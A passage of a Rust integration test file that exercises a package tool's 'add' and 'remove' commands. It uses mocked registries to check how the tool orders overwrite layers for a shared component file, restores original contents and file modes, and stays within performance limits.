                    "u2": make_ow(&p, "u2", "// A\n", "// B\n", None),
                    "p3": make_ow(&p, "p3", "// B\n", "// A\n", Some(3)),
                    "u4": make_ow(&p, "u4", "// A\n", "// C\n", None),
                    "u5": make_ow(&p, "u5", "// C\n", "// B\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["u1"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["p3"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["u4"]["files"][mp]["layer"].as_u64(), Some(4));
        assert_eq!(st["packages"]["u5"]["files"][mp]["layer"].as_u64(), Some(5));
        for pkg in ["@t/top", "u5", "u4", "p3", "u2", "u1"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p.read_file(mp), "// U\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            let mode = std::fs::metadata(p.path().join(mp))
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o600);
        }
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // Part 2: Interior bridge-oscillation cycle stays in gap (`p0@1, u1..u4, p1@6`).
    {
        let p = setup();
        p.write_file(mp, "// B\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_cr("// A\n", Some(1)),
                    "u1": make_ow(&p, "u1", "// A\n", "// B\n", None),
                    "u2": make_ow(&p, "u2", "// B\n", "// A\n", None),
                    "u3": make_ow(&p, "u3", "// A\n", "// B\n", None),
                    "u4": make_ow(&p, "u4", "// B\n", "// C\n", None),
                    "p1": make_ow(&p, "p1", "// C\n", "// B\n", Some(6)),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p0"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["u4"]["files"][mp]["layer"].as_u64(), Some(5));
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(6));
    }

    // Part 3: Multi-hop Create prefix + recreated live Create(A), departed interior
    // disk_digest in Slot k, and `feeds_pinned_gap` preserving co-owned Creates on
    // live top cycle return.
    {
        // 3a: 2-hop Create prefix + recreated Create(A).
        let p = setup();
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "u1": make_cr("// A\n", None),
                    "u2": make_ow(&p, "u2", "// A\n", "// B\n", None),
                    "p0": make_ow(&p, "p0", "// B\n", "// C\n", Some(3)),
                    "u3": make_ow(&p, "u3", "// C\n", "// D\n", None),
                    "u4": make_cr("// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(2));
        assert_eq!(st["packages"]["p0"]["files"][mp]["layer"].as_u64(), Some(3));
        assert_eq!(st["packages"]["u3"]["files"][mp]["layer"].as_u64(), Some(4));
        let top_create_layers = [
            st["packages"]["u1"]["files"][mp]["layer"].as_u64().unwrap(),
            st["packages"]["u4"]["files"][mp]["layer"].as_u64().unwrap(),
        ];
        assert!(top_create_layers.contains(&1) && top_create_layers.contains(&5));

        // 3b: Departed interior disk_digest in Slot k (`p1@1, u1(X->A), u2(A->C), @s/z(Create A)`).
        let p2 = setup();
        p2.write_file(mp, "// A\n");
        p2.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_cr("// X\n", Some(1)),
                    "u1": make_ow(&p2, "u1", "// X\n", "// A\n", None),
                    "u2": make_ow(&p2, "u2", "// A\n", "// C\n", None),
                    "@s/z": make_shadcn_cr("z", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p2)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st2: serde_json::Value =
            serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st2["packages"]["p1"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st2["packages"]["u1"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st2["packages"]["u2"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        assert_eq!(
            st2["packages"]["@s/z"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );

        // 3c: Live top cycle return keeps bottom Create co-owners merged at layer 1.
        let p3 = setup();
        p3.write_file(mp, "// A\n");
        p3.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "n1": make_cr("// A\n", None),
                    "n2": make_cr("// A\n", None),
                    "p0": make_ow(&p3, "p0", "// A\n", "// B\n", Some(2)),
                    "u1": make_ow(&p3, "u1", "// B\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p3)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st3: serde_json::Value =
            serde_json::from_str(&p3.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st3["packages"]["n1"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st3["packages"]["n2"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st3["packages"]["p0"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st3["packages"]["u1"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );

        // 3d: Dual create_seed_lv keeps live pinned Create path ahead of dead branch.
        let p4 = setup();
        p4.write_file(mp, "// E\n");
        p4.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p0": make_cr("// A\n", Some(1)),
                    "u1": make_ow(&p4, "u1", "// A\n", "// B\n", None),
                    "u2": make_ow(&p4, "u2", "// B\n", "// C\n", None),
                    "a_dead": make_ow(&p4, "a_dead", "// B\n", "// D\n", None),
                    "z_cr": make_cr("// Z\n", None),
                    "z_ow": make_ow(&p4, "z_ow", "// Z\n", "// C\n", None),
                    "p1": make_ow(&p4, "p1", "// C\n", "// E\n", Some(7)),
                }
            }))
            .unwrap(),
        );
        lpm(&p4)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st4: serde_json::Value =
            serde_json::from_str(&p4.read_file("lpm-sources.json")).unwrap();
        let l_u1 = st4["packages"]["u1"]["files"][mp]["layer"]
            .as_u64()
            .unwrap();
        let l_dead = st4["packages"]["a_dead"]["files"][mp]["layer"]
            .as_u64()
            .unwrap();
        assert!(l_u1 < l_dead, "u1 ({l_u1}) must precede a_dead ({l_dead})");
    }

    // Part 4: Performance scale guards for consecutive distinct seams and shared
    // hub broken gaps (must run in linear time, well under 3s even in debug).
    {
        // 4a: 1,000 consecutive pinned layers + 1,000-edge chain.
        let p = setup();
        p.write_file(mp, "// EDITED\n");
        let mut pkgs = serde_json::Map::new();
        let n = 1_000usize;
        for i in 0..n {
            let bak = digest_of(&format!("// F{i}\n"));
            let inst = digest_of(&format!("// F{}\n", i + 1));
            pkgs.insert(
                format!("pin-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": { mp: {
                        "source": "shared.tsx",
                        "digest": inst,
                        "action": "overwrite",
                        "originalDigest": bak,
                        "layer": (i as u64) + 1
                    }}
                }),
            );
            pkgs.insert(
                format!("chn-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": { mp: {
                        "source": "shared.tsx",
                        "digest": digest_of(&format!("// X{}\n", i + 1)),
                        "action": "overwrite",
                        "originalDigest": digest_of(&format!("// X{i}\n")),
                    }}
                }),
            );
            if i + 1 < n {
                pkgs.insert(
                    format!("hub-{i:04}"),
                    json!({
                        "version": "1.0.0",
                        "files": { mp: {
                            "source": "shared.tsx",
                            "digest": digest_of("// X0\n"),
                            "action": "overwrite",
                            "originalDigest": digest_of(&format!("// F{}\n", i + 1)),
                        }}
                    }),
                );
            }
        }
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string(&json!({ "schemaVersion": 4, "packages": pkgs })).unwrap(),
        );
        let start = std::time::Instant::now();
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--dry-run",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let elapsed = start.elapsed();
        assert!(
            elapsed < std::time::Duration::from_secs(3),
            "consecutive-seam backfill took {elapsed:?}"
        );

        // 4b: 500 broken gaps sharing `left_d = A` with distinct `right_d = B_i` stubs
        // + 500-edge chain from `A`.
        let p2 = setup();
        p2.write_file(mp, "// EDITED\n");
        let mut pkgs2 = serde_json::Map::new();
        let n2 = 500usize;
        let d_a = digest_of("// HUB_A\n");
        let d_z = digest_of("// STUB_Z\n");
        for i in 0..n2 {
            let d_bi = digest_of(&format!("// B{i}\n"));
            pkgs2.insert(
                format!("pin-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": { mp: {
                        "source": "shared.tsx",
                        "digest": d_a,
                        "action": "overwrite",
                        "originalDigest": d_bi,
                        "layer": (2 * i + 1) as u64
                    }}
                }),
            );
            pkgs2.insert(
                format!("stub-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": { mp: {
                        "source": "shared.tsx",
                        "digest": d_bi,
                        "action": "overwrite",
                        "originalDigest": d_z,
                    }}
                }),
            );
            let ch_bak = if i == 0 {
                d_a.clone()
            } else {
                digest_of(&format!("// C{}\n", i - 1))
            };
            pkgs2.insert(
                format!("chn-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": { mp: {
                        "source": "shared.tsx",
                        "digest": digest_of(&format!("// C{i}\n")),
                        "action": "overwrite",
                        "originalDigest": ch_bak,
                    }}
                }),
            );
        }
        p2.write_file(
            "lpm-sources.json",
            &serde_json::to_string(&json!({ "schemaVersion": 4, "packages": pkgs2 })).unwrap(),
        );
        let start2 = std::time::Instant::now();
        lpm(&p2)
            .args([
                "add",
                "@t/top",
                "--force",
                "--dry-run",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let elapsed2 = start2.elapsed();
        assert!(
            elapsed2 < std::time::Duration::from_secs(3),
            "shared-hub broken-gap backfill took {elapsed2:?}"
        );
    }

    // Part 5: Mixed shadcn + native `--dry-run` handoff parity and mixed case-alias
    // real delivery transaction safety.
    {
        let lpm_mock = MockRegistry::start().await;
        type VersionFiles<'a> = (&'a str, &'a [(&'a str, &'a [u8])]);
        async fn mount_pkg(mock: &MockRegistry, pkg: &str, versions: &[VersionFiles<'_>]) {
            let tarballs: Vec<(&str, Vec<u8>)> = versions
                .iter()
                .map(|(v, files)| {
                    (
                        *v,
                        crate::support::mock_registry::make_tarball_with_files(pkg, v, files),
                    )
                })
                .collect();
            let mut ver_map = serde_json::Map::new();
            let latest = versions.last().unwrap().0;
            for (v, tb) in &tarballs {
                ver_map.insert(
                    (*v).to_string(),
                    serde_json::json!({
                        "name": pkg,
                        "version": v,
                        "dist": {
                            "tarball": mock.tarball_url(pkg, v),
                            "integrity": crate::support::mock_registry::compute_integrity(tb)
                        }
                    }),
                );
            }
            let meta = serde_json::json!({
                "name": pkg,
                "dist-tags": { "latest": latest },
                "versions": ver_map
            });
            mock.with_package_metadata_and_tarballs(pkg, meta, &tarballs)
                .await;
        }

        mount_pkg(
            &lpm_mock,
            "native-b",
            &[
                (
                    "2.0.0",
                    &[
                        (
                            "lpm.config.json",
                            br#"{"ecosystem":"js","files":[{"src":"shared.tsx"}]}"#,
                        ),
                        ("shared.tsx", b"// NAT2\n"),
                    ],
                ),
                (
                    "3.0.0",
                    &[
                        (
                            "lpm.config.json",
                            br#"{"ecosystem":"js","files":[{"src":"other-n.tsx"}]}"#,
                        ),
                        ("other-n.tsx", b"// OTHER-N\n"),
                    ],
                ),
                (
                    "4.0.0",
                    &[
                        (
                            "lpm.config.json",
                            br#"{"ecosystem":"js","files":[{"src":"sub"}]}"#,
                        ),
                        ("sub", b"// FILE-AT-DIR\n"),
                    ],
                ),
            ],
        )
        .await;

        // 5a: Pre-Pass-2 OutOfGraph transfer into native-b (both write and stale Restore).
        for native_spec in ["native-b@2.0.0", "native-b@3.0.0"] {
            let p = setup();
            p.write_file(mp, "// V2\n");
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "@t/s-drop": make_shadcn_ow(&p, "@t/s-drop", "s-drop", "// U\n", "// V1\n", Some(1)),
                        "native-b": make_ow(&p, "native-b", "// V1\n", "// V2\n", Some(2)),
                    }
                }))
                .unwrap(),
            );
            let mut args = vec![
                "add",
                "@t/s-drop",
                "@t/s-v2",
                native_spec,
                "--path",
                "src/components/ui",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ];
            if native_spec == "native-b@2.0.0" {
                args.push("--force");
            }
            crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args(&args)
                .assert()
                .success();
        }

        // 5b: Preserved stale file kept in handoff -> native-b@3.0.0 predicts `preserve`.
        {
            let p = setup();
            p.write_file(mp, "// V1\n");
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "@t/s-drop": make_shadcn_cr("s-drop", "// V1\n", Some(1)),
                        "native-b": make_cr("// V1\n", Some(1)),
                    }
                }))
                .unwrap(),
            );
            let dry = crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/s-drop",
                    "native-b@3.0.0",
                    "--path",
                    "src/components/ui",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .output()
                .unwrap();
            assert!(dry.status.success());
            let j: serde_json::Value = serde_json::from_slice(&dry.stdout).unwrap();
            assert_eq!(j["items"][0]["stale_files"][0]["action"], "preserve");
            assert_eq!(j["items"][1]["stale_files"][0]["action"], "preserve");
        }

        // 5c: Out-of-graph co-owner digest refresh -> non-force mixed dry-run reports
        // `overwrite, overwrite` matching real delivery.
        {
            let p = setup();
            p.write_file(mp, "// OLD\n");
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "@t/s-v2": make_shadcn_cr("s-v2", "// OLD\n", Some(1)),
                        "native-b": make_cr("// OLD\n", Some(1)),
                    }
                }))
                .unwrap(),
            );
            let dry = crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/s-v2",
                    "native-b@2.0.0",
                    "--path",
                    "src/components/ui",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .output()
                .unwrap();
            assert!(dry.status.success());
            let j: serde_json::Value = serde_json::from_slice(&dry.stdout).unwrap();
            assert_eq!(j["items"][0]["files"][0]["action"], "overwrite");
            assert_eq!(j["items"][1]["files"][0]["action"], "overwrite");
        }

        // 5d: Shadcn dependency handoff prevents false `dependencies_removed` on native.
        {
            let p = TempProject::empty(
                r#"{"name":"app","version":"1.0.0","dependencies":{"clsx":"^2.0.0"}}"#,
            );
            write_shadcn_project_configs(
                &p,
                json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
            );
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "native-b": {
                            "version": "2.0.0",
                            "files": {},
                            "dependencies": {
                                "clsx": { "spec": "^2.0.0", "section": "dependencies", "inserted": true }
                            }
                        }
                    }
                }))
                .unwrap(),
            );
            let dry = crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/s-dep",
                    "native-b@3.0.0",
                    "--path",
                    "src/components/ui",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-skills",
                ])
                .output()
                .unwrap();
            assert!(dry.status.success());
            let j: serde_json::Value = serde_json::from_slice(&dry.stdout).unwrap();
            assert!(
                j["items"][1]
                    .get("dependencies_removed")
                    .is_none_or(|v| v.as_array().is_some_and(Vec::is_empty)),
                "unexpected dependencies_removed: {}",
                j["items"][1]
            );
        }

        // 5e: Planned ancestor directory conflict fails in mixed `--dry-run`.
        {
            let p = setup();
            crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/s-nested",
                    "native-b@4.0.0",
                    "--path",
                    "src/components/ui",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .failure();
        }

        // 5f: Orphan transitive shadcn record pruned in mixed `--dry-run` handoff.
        {
            let p = setup();
            p.write_file(mp, "// V1\n");
            let mut orphan = make_shadcn_cr("orphan-child", "// V1\n", Some(1));
            orphan["transitive"] = json!(true);
            orphan["requiredBy"] = json!(["@t/s-parent-drop-regdep"]);
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "@t/s-parent-drop-regdep": {
                            "version": "sha256-old",
                            "source": {
                                "kind": "shadcn",
                                "url": format!("{}/r/s-parent-drop-regdep.json", shadcn_server.uri()),
                                "itemDigest": "sha256-old",
                                "itemName": "s-parent-drop-regdep"
                            },
                            "files": {}
                        },
                        "@t/orphan-child": orphan,
                        "native-b": make_cr("// V1\n", Some(1)),
                    }
                }))
                .unwrap(),
            );
            let dry = crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/s-parent-drop-regdep",
                    "native-b@3.0.0",
                    "--path",
                    "src/components/ui",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .output()
                .unwrap();
            assert!(dry.status.success());
            let j: serde_json::Value = serde_json::from_slice(&dry.stdout).unwrap();
            assert_eq!(j["items"][1]["stale_files"][0]["action"], "remove");
        }

        // 5g: Mixed batch with case-only alias (`@t/top-upper` `Shared.tsx` +
        // `native-b@2.0.0` `shared.tsx`) succeeds cleanly in both dry-run and real
        // delivery without wedging the recovery journal, and unwinds cleanly.
        {
            let p = setup();
            p.write_file(mp, "// USER-ORIG\n");
            crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/top-upper",
                    "native-b@2.0.0",
                    "--path",
                    "src/components/ui",
                    "--force",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
            crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/top-upper",
                    "native-b@2.0.0",
                    "--path",
                    "src/components/ui",
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
            assert_eq!(p.read_file(mp), "// NAT2\n");
            lpm(&p).args(["remove", "native-b"]).assert().success();
            lpm(&p).args(["remove", "@t/top-upper"]).assert().success();
            assert_eq!(p.read_file(mp), "// USER-ORIG\n");
            assert!(!p.file_exists("lpm-sources.json"));
        }
    }
}

#[tokio::test]
async fn shadcn_backfill_bridge_priority_mode_tiebreak_orphan_parity_and_alias_rollback() {
    use serde_json::json;
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    let shadcn_server = MockServer::start().await;
    for (name, files) in [
        (
            "top",
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n" }]),
        ),
        (
            "top-upper",
            json!([{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// TOP-UPPER\n" }]),
        ),
        (
            "s-parent-drop",
            json!([{ "path": "ui/parent.tsx", "type": "registry:ui", "content": "// PARENT\n" }]),
        ),
    ] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(ResponseTemplate::new(200).set_body_json(json!({
                "name": name,
                "type": "registry:ui",
                "dependencies": [],
                "files": files
            })))
            .mount(&shadcn_server)
            .await;
    }

    let mp = "src/components/ui/shared.tsx";
    let digest_of = |s: &str| {
        use sha2::{Digest as _, Sha256};
        format!("sha256-{}", hex::encode(Sha256::digest(s.as_bytes())))
    };
    let backup_rel = |pkg: &str, rel: &str| {
        use sha2::{Digest as _, Sha256};
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update(b"\0");
        h.update(rel.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };
    let make_ow_mode =
        |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>, mode: u32| {
            let bp = backup_rel(pkg, mp);
            p.write_file(&bp, bak);
            let mut f = json!({
                "source": "shared.tsx",
                "digest": digest_of(inst),
                "action": "overwrite",
                "originalDigest": digest_of(bak),
                "originalMode": mode,
            });
            if let Some(l) = layer {
                f["layer"] = json!(l);
            }
            json!({ "version": "1.0.0", "files": { mp: f } })
        };
    let make_ow = |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>| {
        make_ow_mode(p, pkg, bak, inst, layer, 0o644)
    };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut f = json!({
            "source": "shared.tsx",
            "digest": digest_of(inst),
            "action": "create",
        });
        if let Some(l) = layer {
            f["layer"] = json!(l);
        }
        json!({ "version": "1.0.0", "files": { mp: f } })
    };
    let setup = || {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p
    };

    // Part 1: Equal-length interior bridge competes with prefix + tail
    // (`g:U->D, f:D->B, e:B->D@3, d:D->C, c:C->A, b:A->B@6, a:B->A`, disk=`A`).
    {
        let p = setup();
        p.write_file(mp, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "g": make_ow(&p, "g", "// U\n", "// D\n", None),
                    "f": make_ow(&p, "f", "// D\n", "// B\n", None),
                    "e": make_ow(&p, "e", "// B\n", "// D\n", Some(3)),
                    "d": make_ow(&p, "d", "// D\n", "// C\n", None),
                    "c": make_ow(&p, "c", "// C\n", "// A\n", None),
                    "b": make_ow(&p, "b", "// A\n", "// B\n", Some(6)),
                    "a": make_ow(&p, "a", "// B\n", "// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["g"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(
            st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
            Some(8)
        );
        let mut ordered_pkgs: Vec<(u64, String)> = st["packages"]
            .as_object()
            .unwrap()
            .iter()
            .map(|(k, v)| (v["files"][mp]["layer"].as_u64().unwrap(), k.clone()))
            .collect();
        ordered_pkgs.sort_by_key(|a| std::cmp::Reverse(a.0));
        for (_, pkg) in ordered_pkgs {
            lpm(&p).args(["remove", &pkg]).assert().success();
        }
        assert_eq!(p.read_file(mp), "// U\n");
    }

    // Part 2: Non-default mode `0600` wins parallel overwrite tie-break in Eulerian ordering.
    {
        let p = setup();
        p.write_file(mp, "// C\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "z": make_ow_mode(&p, "z", "// A\n", "// B\n", None, 0o600),
                    "y": make_ow(&p, "y", "// B\n", "// A\n", None),
                    "x": make_ow(&p, "x", "// A\n", "// B\n", None),
                    "pin": make_ow(&p, "pin", "// B\n", "// C\n", Some(4)),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        for pkg in ["@t/top", "pin", "x", "y", "z"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p.read_file(mp), "// A\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            let mode = std::fs::metadata(p.path().join(mp))
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o600);
        }
    }

    // Part 3: Mixed-layer edge cases (pinned[0]@1 + live Create, multi-hop rootless
    // prefix + live Create, full budget prefix + live Create, preferred_start vs Create,
    // buried pre-pinned edge not merged via fwd_from_last_pinned, Pass 4b before tail).
    {
        // 3a: p1@1(U->A, 0600), u2(Create U), disk=U -> p1@1, u2@2.
        let p = setup();
        p.write_file(mp, "// U\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "p1": make_ow_mode(&p, "p1", "// U\n", "// A\n", Some(1), 0o600),
                    "u2": make_cr("// U\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["p1"]["files"][mp]["layer"].as_u64(), Some(1));
        assert_eq!(st["packages"]["u2"]["files"][mp]["layer"].as_u64(), Some(2));

        // 3b: u0(Z->X, 0600), u1(X->U), p1(U->A@3), u2(Create U), disk=U -> 1,2,3,4.
        let p2 = setup();
        p2.write_file(mp, "// U\n");
        p2.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "u0": make_ow_mode(&p2, "u0", "// Z\n", "// X\n", None, 0o600),
                    "u1": make_ow(&p2, "u1", "// X\n", "// U\n", None),
                    "p1": make_ow(&p2, "p1", "// U\n", "// A\n", Some(3)),
                    "u2": make_cr("// U\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p2)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st2: serde_json::Value =
            serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st2["packages"]["u0"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st2["packages"]["u1"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st2["packages"]["p1"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        assert_eq!(
            st2["packages"]["u2"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );

        // 3c: pkg1(A->B), pkg2(B->C@2), pkg3(Create A), disk=A -> 1,2,3.
        let p3 = setup();
        p3.write_file(mp, "// A\n");
        p3.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "pkg1": make_ow(&p3, "pkg1", "// A\n", "// B\n", None),
                    "pkg2": make_ow(&p3, "pkg2", "// B\n", "// C\n", Some(2)),
                    "pkg3": make_cr("// A\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p3)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st3: serde_json::Value =
            serde_json::from_str(&p3.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st3["packages"]["pkg3"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st3["packages"]["pkg1"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st3["packages"]["pkg2"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );

        // 3d: pkg1(Create A@1), pkg2(A->D), pkg3(Create D), pkg4(D->E@4), disk=E -> 1,2,3,4.
        let p4 = setup();
        p4.write_file(mp, "// E\n");
        p4.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "pkg1": make_cr("// A\n", Some(1)),
                    "pkg2": make_ow(&p4, "pkg2", "// A\n", "// D\n", None),
                    "pkg3": make_cr("// D\n", None),
                    "pkg4": make_ow(&p4, "pkg4", "// D\n", "// E\n", Some(4)),
                }
            }))
            .unwrap(),
        );
        lpm(&p4)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st4: serde_json::Value =
            serde_json::from_str(&p4.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st4["packages"]["pkg1"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st4["packages"]["pkg2"]["files"][mp]["layer"].as_u64(),
